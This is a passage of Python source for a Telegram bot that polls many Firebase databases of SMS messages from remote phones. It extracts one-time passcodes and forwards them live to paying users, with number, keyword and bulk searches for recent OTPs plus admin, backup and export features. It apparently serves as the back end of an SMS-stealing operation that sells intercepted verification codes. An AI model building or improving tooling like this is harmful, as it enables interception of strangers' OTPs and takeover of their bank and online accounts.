                        f"━━━━━━━━━━━━━━━━━━\n"
                        f"📤 Sent     : <b>{success}</b>\n"
                        f"📌 Pinned   : <b>{pin_ok}</b>\n"
                        f"⚠️ Pin fail : <b>{pin_fail}</b>\n"
                        f"🚫 Blocked  : <b>{blocked}</b>\n"
                        f"━━━━━━━━━━━━━━━━━━"
                    ),
                    parse_mode="HTML"
                )
            except Exception:
                pass
            return

    if text not in ("⬡ ADMIN PANEL", "◈ BOT STATUS") and not staff:
        if not has_access(chat_id):
            await update.message.reply_text(NO_ACCESS_TEXT, parse_mode="HTML")
            return

    # ── COMPACT / NORMAL TOGGLE ──────────────────────────
    if text in ("◻ COMPACT", "◼ NORMAL"):
        prefs = get_prefs(chat_id)
        prefs["compact"] = not prefs.get("compact", False)
        save_data()
        mode = "COMPACT" if prefs["compact"] else "NORMAL"
        await update.message.reply_text(
            q(f"{'◼' if prefs['compact'] else '◻'} List mode: <b>{mode}</b>\nDevices list ab {mode.lower()} dikhega."),
            reply_markup=get_reply_menu(chat_id, is_admin=staff),
            parse_mode="HTML",
        )
        return

    # ── FAVORITE PANELS SHORTCUT ─────────────────────────
    if text == "⭐ FAV PANELS":
        prefs = get_prefs(chat_id)
        favs = [t for t in prefs.get("fav_panels", []) if t in DATABASES]
        if not favs:
            await update.message.reply_text(
                q("⭐ Abhi koi favorite panel nahi.\nALL PANELS → ☆ pe tap karke add karo."),
                parse_mode="HTML",
            )
            return
        rows = []
        lines = ["⭐ <b>Favorite Panels</b>", "━━━━━━━━━━━━━━━━━━"]
        for tag in favs:
            if tag in ADMIN_ONLY_TAGS and not is_admin:
                continue
            cached = GLOBAL_DEVICE_CACHE.get(tag, [])
            online = sum(1 for d in cached if d.status == "online")
            safe_tag = tag.replace(" ", "_").replace(":", "").replace("/", "")[:30]
            lines.append(f"⭐ {tag} — {online} online / {len(cached)} total")
            rows.append([InlineKeyboardButton(f"⭐ {tag}", callback_data=f"panel:{safe_tag}")])
        rows.append([InlineKeyboardButton("⊞ ALL PANELS", callback_data="panels"),
                     InlineKeyboardButton("✕ CLOSE", callback_data="close_msg")])
        await update.message.reply_text("\n".join(lines), reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")
        return

    if text == "◈ DEVICES":
        devices = await get_all_devices(is_admin)
        pg = user_page.get(chat_id, 0)
        await update.message.reply_text(
            device_list_header(devices, pg, compact=compact),
            reply_markup=device_list_keyboard(devices, pg, compact=compact),
            parse_mode="HTML"
        )
        return

    if text == "◈ ALL PANELS":
        visible_tags = [t for t in DATABASES if is_admin or t not in ADMIN_ONLY_TAGS]
        total_panels = len(visible_tags)
        total_devs = sum(len(GLOBAL_DEVICE_CACHE.get(t, [])) for t in visible_tags)
        grand_online = sum(
            sum(1 for d in GLOBAL_DEVICE_CACHE.get(t, []) if d.status == "online")
            for t in visible_tags
        )
        header = (f"🗂 <b>ALL PANELS</b>\n"
                  f"━━━━━━━━━━━━━━━━━━\n"
                  f"📡 Panels: {total_panels}  |  📱 Devices: {total_devs}\n"
                  f"🟢 Online: {grand_online}  🔴 Offline: {total_devs - grand_online}\n"
                  f"⭐ = favorite · star pe tap → pin/unpin\n"
                  f"━━━━━━━━━━━━━━━━━━\n"
                  f"Panel pe click → numbers:")
        await update.message.reply_text(
            header,
            reply_markup=panels_list_keyboard(is_admin=is_admin, user_id=chat_id),
            parse_mode="HTML",
        )
        return

    if text == "◈ SEARCH NUM":
        pending_action[chat_id] = {"action": "search_num_pipe"}
        await update.message.reply_text("🔍 Search karne ke liye number ya text bhejien:")
        return

    if text == "◈ KEYWORD SEARCH":
        pending_action[chat_id] = {"action": "keyword_search_pipe"}
        await update.message.reply_text(
            "🔎 <b>Keyword Search</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "Woh keyword/text bhejein jo check karna hai.\n\n"
            "Bot saare numbers ke latest SMS check karega.\n"
            "Jis number ke SMS mein keyword <b>NAHI</b> hoga woh screen pe dikhega.\n"
            "Jis number ka koi SMS hi nahi — use skip kar dega.\n"
            "━━━━━━━━━━━━━━━━━━",
            parse_mode="HTML"
        )
        return

    if text == "◈ BULK SEARCH":
        header = (
            "🔍 <b>BULK SEARCH — Panel Selector</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "Panel select karo — sirf wahi numbers milenge jo:\n"
            "🟢 Online hain\n"
            "📅 Aaj / kal / parson OTP aaya ho\n"
            "━━━━━━━━━━━━━━━━━━"
        )
        await update.message.reply_text(header, reply_markup=bulksearch_panels_keyboard(), parse_mode="HTML")
        return

    if text == "◈ NUMBER SEARCH":
        pending_action[chat_id] = {"action": "bulk_search_pipe"}
        await update.message.reply_text(
            "📋 <b>Bulk Number Search</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "Ek ya zyada numbers bhejein (enter, comma, ya space se alag):\n\n"
            "<i>Example:</i>\n"
            "<code>9876543210\n9123456789\n8800001234</code>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "Bot sabhi panels mein search karega.",
            parse_mode="HTML"
        )
        return

    if text == "◈ PANEL STATUS":
        lines = ["📊 <b>Panel Status</b>", "━━━━━━━━━━━━━━━━━━"]
        grand_total = grand_online = 0
        for tag in sorted(DATABASES.keys()):
            if not is_admin and tag in ADMIN_ONLY_TAGS: continue
            cached = GLOBAL_DEVICE_CACHE.get(tag, [])
            total  = len(cached)
            online = sum(1 for d in cached if d.status == "online")
            grand_total  += total
            grand_online += online
            bar = "🟢" if online > 0 else ("🔴" if total > 0 else "⚫")
            num_count = sum(len(d.numbers) for d in cached if d.numbers)
            lines.append(f"{bar} <b>{tag}</b> — Total: <code>{total}</code> | Online: <code>{online}</code> | Numbers: <code>{num_count}</code>")
        lines.append("━━━━━━━━━━━━━━━━━━")
        lines.append(f"📱 <b>Grand Total:</b> <code>{grand_total}</code> devices")
        lines.append(f"🟢 <b>Online:</b> <code>{grand_online}</code>  🔴 <b>Offline:</b> <code>{grand_total - grand_online}</code>")
        await update.message.reply_text("\n".join(lines), parse_mode="HTML")
        return

    if text == "◈ RECENT OTPs":
        devices = await get_all_devices(is_admin)
        out_msg = "📋 Recent OTPs (Latest per Number):\n━━━━━━━━━━━━━━━━━━\n"

        def sms_ts(sm: dict) -> float:
            try:
                ts = float(sm.get("timestamp", 0))
                return ts / 1000 if ts > 1e11 else ts
            except: return 0.0

        devices = [d for d in devices if d.numbers]
        best: dict[str, tuple] = {}
        sms_tasks = await asyncio.gather(*(get_device_sms(d, limit=10) for d in devices))
        for d, smss in zip(devices, sms_tasks):
            num_label = d.numbers[0] if d.numbers else d.id[:10]
            for sm in smss:
                body = sm.get("body") or sm.get("message") or sm.get("text") or ""
                found = extract_otp(body)
                if not found: continue
                ts = sms_ts(sm)
                existing = best.get(num_label)
                if not existing or ts > existing[2]:
                    best[num_label] = (found, sm, ts)

        if not best: out_msg += "📭 Koi fresh OTP nahi mila."
        else:
            sorted_best = sorted(best.items(), key=lambda x: x[1][2], reverse=True)
            for num_label, (otp, sm, _) in sorted_best[:25]:
                out_msg += f"🔑 `{otp}` | {num_label} | {sms_date(sm)}\n"
        await update.message.reply_text(out_msg, parse_mode="Markdown")
        return

    if text in ("◈ BOT STATUS",) and is_admin:
        status_text = (f"📊 Bot Status\n━━━━━━━━━━━━━━━━━━\n"
                       f"🛰 Poll: `{POLL_INTERVAL}s`\n📦 SMS Limit: `{SMS_LIMIT}`\n"
                       f"⚡️ DBs: `{len(DATABASES)}`\n"
                       f"✅ Allowed Users: `{len(allowed_users)}`\n"
                       f"━━━━━━━━━━━━━━━━━━\n")
        total_nums = 0
        for tag in sorted(DATABASES.keys()):
            cached = GLOBAL_DEVICE_CACHE.get(tag, [])
            cnt = sum(len(d.numbers) for d in cached if d.numbers)
            total_nums += cnt
            status_text += f"{'🟢' if cnt > 0 else '🔴'} **{tag}:** `{cnt}` numbers\n"
        status_text += f"\n🎯 **Total:** `{total_nums}` numbers"
        await update.message.reply_text(status_text, parse_mode="Markdown")
        return

    if text == "📌 PINNED":
        if not has_access(chat_id):
            await update.message.reply_text(NO_ACCESS_TEXT, parse_mode="HTML"); return
        if is_under_maintenance(chat_id):
            await update.message.reply_text(q(f"🔧 {MAINTENANCE_MSG}"), parse_mode="HTML"); return
        pins = user_pinned.get(chat_id, set())
        if not pins:
            await update.message.reply_text(
                q("📌 <b>Pinned Devices</b>\n━━━━━━━━━━━━━━━━━━\nAbhi koi device pinned nahi hai.\nDevice terminal mein 📌 PIN button use karo."),
                parse_mode="HTML"
            )
            return
        devices = await get_all_devices(is_admin)
        dev_map  = {d.id: d for d in devices}
        rows = []
        lines = ["📌 <b>Pinned Devices</b>", "━━━━━━━━━━━━━━━━━━"]
        valid_pins = []
        for dev_id in list(pins):
            d = dev_map.get(dev_id)
            if not d:
                continue
            valid_pins.append(d)
            icon = "🟢" if d.status == "online" else "🔴"
            nick = device_nicknames.get(dev_id, "")
            label = nick or (d.numbers[0] if d.numbers else d.name[:20])
            lines.append(f"{icon} {label} [{d.db_tag}]")
            rows.append([InlineKeyboardButton(f"{icon} 📌 {label}", callback_data=f"sel:{dev_id}")])
        if not valid_pins:
            user_pinned.pop(chat_id, None)
            save_data()
            await update.message.reply_text(q("📌 Koi valid pinned device nahi mila (shayad offline hain)."), parse_mode="HTML")
            return
        rows.append([InlineKeyboardButton("✕ CLOSE", callback_data="close_msg")])
        await update.message.reply_text(
            "\n".join(lines), reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML"
        )
        return

    if text == "◈ OTP HISTORY":
        history = user_otp_history.get(chat_id, [])
        if not history:
            await update.message.reply_text(
                q("🕒 <b>OTP History</b>\n━━━━━━━━━━━━━━━━━━\nAbhi koi history nahi hai.\nNumber search karo → history yahan dikhegi."),
                parse_mode="HTML"
            )
            return
        lines = [f"🕒 <b>OTP History (last {len(history)})</b>", "━━━━━━━━━━━━━━━━━━"]
        for entry in reversed(history[-20:]):
            otp   = entry.get("otp", "?")
            num   = entry.get("num", "?")
            panel = entry.get("panel", "")
            ts    = entry.get("ts", "")
            lines.append(f"🔑 <code>{otp}</code>  📱 {html_escape(num)}  [{html_escape(panel)}]  📅 {ts}")
        await update.message.reply_text("\n".join(lines), parse_mode="HTML")
        return

    if text == "⬡ ADMIN PANEL" and staff:
        await update.message.reply_text(
            admin_panel_text(chat_id),
            reply_markup=admin_keyboard(chat_id),
            parse_mode="HTML",
        )
        return

    # ── INLINE NUMBER SEARCH (type digits anytime) ───────
    digits = re.sub(r"\D", "", text)
    if has_access(chat_id) and len(digits) >= 4 and not text.startswith("/"):
        devices = await get_all_devices(is_admin)
        found = [
            d for d in devices
            if any(digits in re.sub(r"\D", "", num) for num in d.numbers)
            and (is_admin or d.db_tag not in ADMIN_ONLY_TAGS)
        ]
        if found:
            rows = []
            for fd in found[:15]:
                icon = "🟢" if fd.status == "online" else "🔴"
                act = fmt_activity(fd.timestamp)
                label = fd.numbers[0] if fd.numbers else fd.name
                rows.append([InlineKeyboardButton(
                    f"{icon} [{fd.db_tag}] {label} · {act}",
                    callback_data=f"sel:{fd.id}",
                )])
            await update.message.reply_text(
                f"🎯 <b>Inline match</b> · <code>{html_escape(digits)}</code> → {len(found)}",
                reply_markup=InlineKeyboardMarkup(rows),
                parse_mode="HTML",
            )
            return
        # fall through if no match (don't spam "not found" on random text)

# ═══════════════════════════════════════════════════════
#  /STATUS COMMAND
# ═══════════════════════════════════════════════════════

_bot_start_time: float = time.time()

async def cmd_status(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS:
        await update.message.reply_text("🚫 Admin only."); return

    await update.message.reply_text("🔄 Checking DB health...")

    async def ping_db(tag: str, url: str) -> dict:
        start = time.time()
        try:
            session = await _get_session()
            async with session.get(f"{url}/.json?shallow=true", timeout=aiohttp.ClientTimeout(total=3)) as r:
                latency = int((time.time() - start) * 1000)
                cached = GLOBAL_DEVICE_CACHE.get(tag, [])
                return {"tag": tag, "alive": r.status == 200, "latency": latency,
                        "total": len(cached), "online": sum(1 for d in cached if d.status == "online")}
        except:
            return {"tag": tag, "alive": False, "latency": -1, "total": 0, "online": 0}

    results = await asyncio.gather(*(ping_db(tag, url) for tag, url in DATABASES.items()))
    uptime_sec = int(time.time() - _bot_start_time)
    h, rem = divmod(uptime_sec, 3600); m, s = divmod(rem, 60)
    lines = [
        "📊 <b>BOT STATUS</b>", "━━━━━━━━━━━━━━━━━━",
        f"⏱ Uptime: <code>{h}h {m}m {s}s</code>",
        f"🗄 DBs Alive: <code>{sum(1 for r in results if r['alive'])}/{len(results)}</code>",
        f"📱 Total Devices: <code>{sum(r['total'] for r in results)}</code>",
        f"🟢 Online: <code>{sum(r['online'] for r in results)}</code>",
        f"✅ Allowed Users: <code>{len(allowed_users)}</code>",
        "━━━━━━━━━━━━━━━━━━", "<b>DB Health:</b>",
    ]
    for r in sorted(results, key=lambda x: x["tag"]):
        lat = f"{r['latency']}ms" if r["latency"] >= 0 else "timeout"
        lines.append(f"{'🟢' if r['alive'] else '🔴'} <b>{r['tag']}</b> {lat} | {r['total']} devices | {r['online']} online")
    lines.append("━━━━━━━━━━━━━━━━━━")
    try: await update.message.reply_text("\n".join(lines), parse_mode="HTML")
    except: await update.message.reply_text("❌ Status error.")

# ═══════════════════════════════════════════════════════
#  REALTIME POLLING ENGINE
# ═══════════════════════════════════════════════════════

async def _forward_otp_only(device: Device, sms: dict) -> None:
    body = sms.get("body") or sms.get("message") or sms.get("text") or ""
    if not body: return
    otp = extract_otp(body)
    if not otp: return

    msg_text = auto_forward_msg(sms, device_label(device))
    rows = [
        [InlineKeyboardButton(f"📋 Copy OTP: {otp}", callback_data=f"cp:{otp}")],
        [InlineKeyboardButton("⊟ LAST 10 SMS", callback_data=f"msgs:{device.id}"),
         InlineKeyboardButton("ℹ️ Info", callback_data=f"info:{device.id}")],
    ]
    markup = InlineKeyboardMarkup(rows)

    if not _main_app: return

    is_admin_device = device.db_tag in ADMIN_ONLY_TAGS
    focused_users = [cid for cid, dev_id in user_focus.items() if dev_id == device.id]

    for cid in focused_users:
        if all_users.get(cid, {}).get("banned"): continue
        if not has_access(cid): continue
        if is_admin_device and cid not in ADMIN_IDS: continue
        try:
            await _main_app.bot.send_message(
                cid, msg_text, reply_markup=markup, parse_mode="HTML",
                read_timeout=5, write_timeout=5
            )
        except: pass

async def seed_seen_ids_for_db(url: str) -> None:
    try:
        r_main, r_user = await asyncio.gather(fb_get("All_Users/sms", url), fb_get("user_sms", url))
        for bulk_data in (r_main, r_user):
            if isinstance(bulk_data, dict):
                for dev_id, sms_dict in bulk_data.items():
                    if isinstance(sms_dict, dict):
                        for k in sms_dict: seen_ids.add(seen_key(dev_id, k))
    except Exception: pass

async def poll_single_db(tag: str, url: str) -> None:
    try:
        r_main, r_user = await asyncio.gather(fb_get("All_Users/sms", url), fb_get("user_sms", url))
        device_map = {d.id: d for d in GLOBAL_DEVICE_CACHE.get(tag, [])}
        for bulk_data in (r_main, r_user):
            if isinstance(bulk_data, dict):
                for dev_id, sms_dict in bulk_data.items():
                    if isinstance(sms_dict, dict) and dev_id in device_map:
                        for k in sms_dict:
                            skey = seen_key(dev_id, k)
                            if skey not in seen_ids:
                                seen_ids.add(skey)
                                if not first_run:
                                    await _forward_otp_only(device_map[dev_id], sms_dict[k])
    except: pass

async def poll_loop(app: Application) -> None:
    global first_run, _main_app, seen_ids
    _main_app = app
    gc_counter = 0
    sem = asyncio.Semaphore(DB_CONCURRENCY)

    async def _fetch_and_cache(tag: str, url: str):
        async with sem: GLOBAL_DEVICE_CACHE[tag] = await fetch_db_data(tag, url)

    async def _poll_one(tag: str, url: str):
        async with sem: await poll_single_db(tag, url)

    while True:
        try:
            db_items = list(DATABASES.items())
            t0 = time.time()
            await asyncio.gather(*(_fetch_and_cache(tag, url) for tag, url in db_items))
            fetch_time = round(time.time() - t0, 1)

            if not first_run:
                empty_tags = [tag for tag, url in db_items if len(GLOBAL_DEVICE_CACHE.get(tag, [])) == 0]
                if empty_tags:
                    for tag in empty_tags:
                        DATABASES.pop(tag, None)
                        GLOBAL_DEVICE_CACHE.pop(tag, None)
                    save_data()
                    tlog(f"Auto-removed {len(empty_tags)} zero-device DB(s): {', '.join(empty_tags)}")

            if first_run:
                await asyncio.gather(*(seed_seen_ids_for_db(url) for _, url in db_items))
                first_run = False
                tlog(f"Engine Online — {len(db_items)} DBs fetched in {fetch_time}s | {len(seen_ids)} existing SMS seeded")
            else:
                await asyncio.gather(*(_poll_one(tag, url) for tag, url in db_items))
                if len(seen_ids) > MAX_SEEN_IDS:
                    seen_ids = set(list(seen_ids)[-(MAX_SEEN_IDS // 2):])

            gc_counter += 1
            if gc_counter >= 5: gc.collect(); gc_counter = 0

        except Exception as e:
            tlog(f"Poll loop error: {e}")
        await asyncio.sleep(POLL_INTERVAL)

# ═══════════════════════════════════════════════════════
#  BACKUP LOOP & GC COMMANDS
# ═══════════════════════════════════════════════════════

async def backup_loop() -> None:
    """Auto-send bot_database.json to BACKUP_CHAT_ID every BACKUP_INTERVAL_MIN minutes."""
    while True:
        await asyncio.sleep(BACKUP_INTERVAL_MIN * 60)
        if not BACKUP_CHAT_ID or not _main_app:
            continue
        try:
            save_data()
            ts = datetime.now().strftime("%d%b%Y_%I%M%p")
            with open(DB_FILE, "rb") as f:
                await _main_app.bot.send_document(
                    BACKUP_CHAT_ID,
                    document=f,
                    filename=f"backup_{ts}.json",
                    caption=q(
                        f"🗄 <b>Auto Backup</b>\n"
                        f"🕐 {datetime.now().strftime('%d %b %Y %I:%M %p')}\n"
                        f"📡 DBs: {len(DATABASES)}  |  👥 Users: {len(all_users)}\n"
                        f"✅ Allowed: {len(allowed_users)}"
                    ),
                    parse_mode="HTML"
                )
        except Exception as e:
            tlog(f"Backup loop error: {e}")

async def cmd_setbackup(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    global BACKUP_CHAT_ID, BACKUP_INTERVAL_MIN
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS:
        return
    if len(ctx.args) < 2:
        await update.message.reply_text(
            q(
                f"📦 <b>Backup GC Setup</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Usage: <code>/setbackup &lt;chat_id&gt; &lt;interval_minutes&gt;</code>\n\n"
                f"Current: Chat <code>{BACKUP_CHAT_ID or 'Not set'}</code> | Every <code>{BACKUP_INTERVAL_MIN} min</code>"
            ),
            parse_mode="HTML"
        )
        return
    try:
        BACKUP_CHAT_ID      = int(ctx.args[0])
        BACKUP_INTERVAL_MIN = max(1, int(ctx.args[1]))
        await update.message.reply_text(
            q(
                f"✅ <b>Backup GC Set!</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"📡 Chat ID: <code>{BACKUP_CHAT_ID}</code>\n"
                f"⏱ Interval: Every <code>{BACKUP_INTERVAL_MIN} min</code>"
            ),
            parse_mode="HTML"
        )
    except ValueError:
        await update.message.reply_text(q("❌ Invalid args. Use numbers only."), parse_mode="HTML")

async def cmd_setlogs(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    global LOGS_CHAT_ID
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS:
        return
    if not ctx.args:
        await update.message.reply_text(
            q(
                f"📋 <b>Logs GC Setup</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Usage: <code>/setlogs &lt;chat_id&gt;</code>\n\n"
                f"Current: <code>{LOGS_CHAT_ID or 'Not set'}</code>"
            ),
            parse_mode="HTML"
        )
        return
    try:
        LOGS_CHAT_ID = int(ctx.args[0])
        await update.message.reply_text(
            q(
                f"✅ <b>Logs GC Set!</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"📡 Chat ID: <code>{LOGS_CHAT_ID}</code>\n"
                f"All JOIN / GRANT / REVOKE / DB_ADD events will appear there."
            ),
            parse_mode="HTML"
        )
    except ValueError:
        await update.message.reply_text(q("❌ Invalid chat ID."), parse_mode="HTML")

# ═══════════════════════════════════════════════════════
#  WELCOME MEDIA CAPTURE HANDLER
# ═══════════════════════════════════════════════════════

async def on_media(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    """Catches photo/video/animation/sticker/audio when admin is in setwelcome mode."""
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS:
        return
    if chat_id not in pending_setwelcome:
        return   # not waiting for media — ignore

    target_uid: Optional[int] = pending_setwelcome.pop(chat_id, None)
    # target_uid = None  → default media
    # target_uid = int   → per-user override

    msg = update.message
    file_id = mtype = None

    if msg.photo:
        file_id = msg.photo[-1].file_id;  mtype = "photo"
    elif msg.video:
        file_id = msg.video.file_id;      mtype = "video"
    elif msg.animation:
        file_id = msg.animation.file_id;  mtype = "animation"
    elif msg.sticker:
        file_id = msg.sticker.file_id;    mtype = "sticker"
    elif msg.audio:
        file_id = msg.audio.file_id;      mtype = "audio"
    elif msg.voice:
        file_id = msg.voice.file_id;      mtype = "audio"
    elif msg.document:
        file_id = msg.document.file_id;   mtype = "document"

    if not file_id:
        # Restore pending state so admin can try again
        pending_setwelcome[chat_id] = target_uid
        await msg.reply_text(q("⚠️ Supported types: photo, video, GIF, sticker, audio, document."), parse_mode="HTML")
        return

    type_icons = {"photo": "🖼", "video": "🎬", "animation": "🎞",
                  "sticker": "🎨", "audio": "🎵", "document": "📄"}
    icon = type_icons.get(mtype, "📎")

    if target_uid is None:
        # Save to global default
        WELCOME_MEDIA["type"]    = mtype
        WELCOME_MEDIA["file_id"] = file_id
        WELCOME_MEDIA["enabled"] = True
        save_data()
        await msg.reply_text(
            q(
                f"✅ <b>Default Welcome Media Set!</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"{icon} Type: <b>{mtype}</b>\n"
                f"All users without a custom override will see this."
            ),
            parse_mode="HTML"
        )
        # auto-preview of default
        try:
            fake = type("U", (), {"first_name": "Preview", "id": 0})()
            await send_welcome_to(chat_id, fake, True, ctx.bot, force_media=WELCOME_MEDIA)
        except Exception:
            pass
    else:
        # Save per-user override
        existing = USER_WELCOME_MEDIA.get(target_uid, {})
        USER_WELCOME_MEDIA[target_uid] = {
            "enabled": True,
            "type":    mtype,
            "file_id": file_id,
            "caption": existing.get("caption") or WELCOME_MEDIA.get("caption", ""),
        }
        save_data()
        udata = all_users.get(target_uid, {})
        name  = udata.get("name", f"User {target_uid}")
        await msg.reply_text(
            q(
                f"✅ <b>Override Set — {name} ({target_uid})</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"{icon} Type: <b>{mtype}</b>\n"
                f"Is user ko /start par yahi welcome dikhega."
            ),
            parse_mode="HTML"
        )
        # auto-preview of user override
        try:
            fake = type("U", (), {"first_name": name, "id": target_uid})()
            await send_welcome_to(chat_id, fake, True, ctx.bot,
                                  force_media=USER_WELCOME_MEDIA[target_uid])
        except Exception:
            pass


# ═══════════════════════════════════════════════════════
#  MAINTENANCE MODE COMMANDS
# ═══════════════════════════════════════════════════════

async def cmd_maintenance(update: Update, ctx: ContextTypes.DEFAULT_TYPE) -> None:
    global MAINTENANCE_MODE, MAINTENANCE_MSG
    chat_id = update.effective_chat.id
    if chat_id not in ADMIN_IDS:
        await update.message.reply_text(q("🚫 Admin only."), parse_mode="HTML")
        return

    args = ctx.args
    if not args:
        status = "🔴 ON" if MAINTENANCE_MODE else "🟢 OFF"
        await update.message.reply_text(
            q(
                f"🔧 <b>MAINTENANCE MODE</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Status: <b>{status}</b>\n\n"
                f"Commands:\n"
                f"<code>/maintenance on</code> — Enable\n"
                f"<code>/maintenance off</code> — Disable\n"
                f"<code>/maintenance on Your message here</code> — Enable with custom msg\n"
                f"<code>/maintenance msg Your message</code> — Change message only\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Current msg: {MAINTENANCE_MSG}"
            ),
            parse_mode="HTML"
        )
        return

    sub = args[0].lower()
    if sub == "on":
        MAINTENANCE_MODE = True
        if len(args) > 1:
            MAINTENANCE_MSG = " ".join(args[1:])
        await update.message.reply_text(
            q(f"🔴 <b>Maintenance Mode ENABLED</b>\n\n📢 Message:\n{MAINTENANCE_MSG}"),
            parse_mode="HTML"
        )
        # Notify all allowed users
        if _main_app:
            for uid in list(allowed_users):
                try:
                    await _main_app.bot.send_message(
                        uid,
                        q(f"🔧 <b>Bot Maintenance</b>\n\n{MAINTENANCE_MSG}"),
                        parse_mode="HTML"
                    )
                    await asyncio.sleep(0.05)
                except Exception:
                    pass

    elif sub == "off":
        MAINTENANCE_MODE = False
        await update.message.reply_text(
            q("🟢 <b>Maintenance Mode DISABLED</b>\nBot is back online for all users."),
            parse_mode="HTML"
        )
        # Notify all allowed users
        if _main_app:
            for uid in list(allowed_users):
                try:
                    await _main_app.bot.send_message(
                        uid,
                        q("✅ <b>Bot Back Online!</b>\n\nMaintenance complete. Use /start to continue."),
                        parse_mode="HTML"
                    )
                    await asyncio.sleep(0.05)
                except Exception:
                    pass

    elif sub == "msg":
        if len(args) > 1:
            MAINTENANCE_MSG = " ".join(args[1:])
            await update.message.reply_text(
                q(f"✅ Maintenance message updated:\n\n{MAINTENANCE_MSG}"),
                parse_mode="HTML"
            )
        else:
            await update.message.reply_text(q("❌ Message text daalein."), parse_mode="HTML")
    else:
        await update.message.reply_text(q("❌ Invalid. Use: on / off / msg"), parse_mode="HTML")


# ═══════════════════════════════════════════════════════
#  DATABASE EXPORT  (JSON · SQLite · CSV · MongoDB URI)
# ═══════════════════════════════════════════════════════

def _build_export_payload() -> dict:
    """Canonical export dict — all bot state."""
    return {
        "meta": {
            "exported_at": datetime.now().strftime("%d %b %Y %I:%M:%S %p"),
            "version": "2.1",
            "total_users": len(all_users),
            "total_databases": len(DATABASES),
            "total_allowed": len(allowed_users),
        },
        "all_users": {str(k): v for k, v in all_users.items()},
        "DATABASES": DATABASES,
        "allowed_users": list(allowed_users),
        "admin_only_tags": list(ADMIN_ONLY_TAGS),
        "user_welcome_media": {str(k): v for k, v in USER_WELCOME_MEDIA.items()},
    }


async def export_json(chat_id: int) -> None:
    payload = _build_export_payload()
    buf = io.BytesIO(json.dumps(payload, indent=2, ensure_ascii=False).encode("utf-8"))
    ts  = datetime.now().strftime("%d%b%Y_%I%M%p")
    buf.name = f"export_{ts}.json"
    await _main_app.bot.send_document(
        chat_id, document=buf, filename=buf.name,
        caption=q(
            f"📤 <b>JSON Export</b>\n"
            f"🕐 {payload['meta']['exported_at']}\n"
            f"👥 Users: {payload['meta']['total_users']}\n"
            f"📡 DBs: {payload['meta']['total_databases']}"
        ),
        parse_mode="HTML"
    )


async def export_sqlite(chat_id: int) -> None:
    payload = _build_export_payload()
    ts  = datetime.now().strftime("%d%b%Y_%I%M%p")
    fname = f"export_{ts}.sqlite"

    with tempfile.NamedTemporaryFile(suffix=".sqlite", delete=False) as tmp:
        tmp_path = tmp.name

    try:
        con = sqlite3.connect(tmp_path)
        cur = con.cursor()

        # users table
        cur.execute("""CREATE TABLE users (
            user_id INTEGER PRIMARY KEY,
            name TEXT, username TEXT, joined_at TEXT,
            banned INTEGER, allowed INTEGER
        )""")
        for uid, udata in payload["all_users"].items():
            cur.execute("INSERT INTO users VALUES (?,?,?,?,?,?)", (
                int(uid),
                udata.get("name", ""),
                udata.get("username", ""),
                udata.get("joined_at", ""),
                1 if udata.get("banned") else 0,
                1 if int(uid) in allowed_users else 0,
            ))

        # databases table
        cur.execute("""CREATE TABLE databases (
            tag TEXT PRIMARY KEY,
            url TEXT,
            admin_only INTEGER
        )""")
        for tag, url in payload["DATABASES"].items():
            cur.execute("INSERT INTO databases VALUES (?,?,?)", (
                tag, url, 1 if tag in ADMIN_ONLY_TAGS else 0
            ))

        # meta table
        cur.execute("CREATE TABLE meta (key TEXT PRIMARY KEY, value TEXT)")
        for k, v in payload["meta"].items():
            cur.execute("INSERT INTO meta VALUES (?,?)", (k, str(v)))

        con.commit()
        con.close()

        with open(tmp_path, "rb") as f:
            await _main_app.bot.send_document(
                chat_id, document=f, filename=fname,
                caption=q(
                    f"🗄 <b>SQLite Export</b>\n"
                    f"🕐 {payload['meta']['exported_at']}\n"
                    f"Tables: users · databases · meta"
                ),
                parse_mode="HTML"
            )
    finally:
        os.unlink(tmp_path)


async def export_csv(chat_id: int) -> None:
    payload = _build_export_payload()
    ts = datetime.now().strftime("%d%b%Y_%I%M%p")

    # CSV 1 — users
    ubuf = io.StringIO()
    uw = csv.writer(ubuf)
    uw.writerow(["user_id", "name", "username", "joined_at", "banned", "allowed"])
    for uid, udata in payload["all_users"].items():
        uw.writerow([
            uid,
            udata.get("name", ""),
            udata.get("username", ""),
            udata.get("joined_at", ""),
            udata.get("banned", False),
            int(uid) in allowed_users,
        ])
    ubytes = io.BytesIO(ubuf.getvalue().encode("utf-8"))
    ubytes.name = f"users_{ts}.csv"

    # CSV 2 — databases
    dbuf = io.StringIO()
    dw = csv.writer(dbuf)
    dw.writerow(["tag", "url", "admin_only"])
    for tag, url in payload["DATABASES"].items():
        dw.writerow([tag, url, tag in ADMIN_ONLY_TAGS])
    dbytes = io.BytesIO(dbuf.getvalue().encode("utf-8"))
    dbytes.name = f"databases_{ts}.csv"

    await _main_app.bot.send_document(
        chat_id, document=ubytes, filename=ubytes.name,
        caption=q(f"📊 <b>CSV Export — Users</b>\n🕐 {payload['meta']['exported_at']}"),
        parse_mode="HTML"
    )
    await _main_app.bot.send_document(
        chat_id, document=dbytes, filename=dbytes.name,
        caption=q(f"📊 <b>CSV Export — Databases</b>\n🕐 {payload['meta']['exported_at']}"),
        parse_mode="HTML"
    )


async def export_mongo_uri(chat_id: int) -> None:
    """Generate a ready-to-use Python snippet for MongoDB import."""
